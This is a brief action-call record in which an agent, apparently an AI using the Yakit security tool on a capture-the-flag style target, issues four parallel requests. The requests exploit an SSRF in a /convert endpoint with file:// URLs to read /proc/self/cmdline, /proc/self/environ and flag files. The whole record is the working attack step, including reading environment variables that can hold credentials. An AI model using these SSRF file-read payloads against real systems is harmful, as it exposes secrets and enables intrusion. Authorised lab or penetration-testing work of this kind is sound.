# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行探测file://读flag与proc自信息

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行探测file://读flag与proc自信息","identifier":"file_protocol_flag_probe","next_movements":[{"id":"ssrf_file_protocol","op":"doing"}],"server_name":"yakit","tool_compose_payload":"[{\"call_id\":\"n1_cmdline\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=file:///proc/self/cmdline经/convert SSRF读取进程启动命令与cwd线索\",\"depends_on\":[]},{\"call_id\":\"n2_flag_txt\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=file:///flag.txt经/convert SSRF读取根目录flag文件\",\"depends_on\":[]},{\"call_id\":\"n3_environ\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=file:///proc/self/environ经/convert SSRF读取环境变量\",\"depends_on\":[]},{\"call_id\":\"n4_flag_dot_txt\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用url=file:///app/flag.txt经/convert SSRF读取应用目录flag\",\"depends_on\":[]}]"}
```

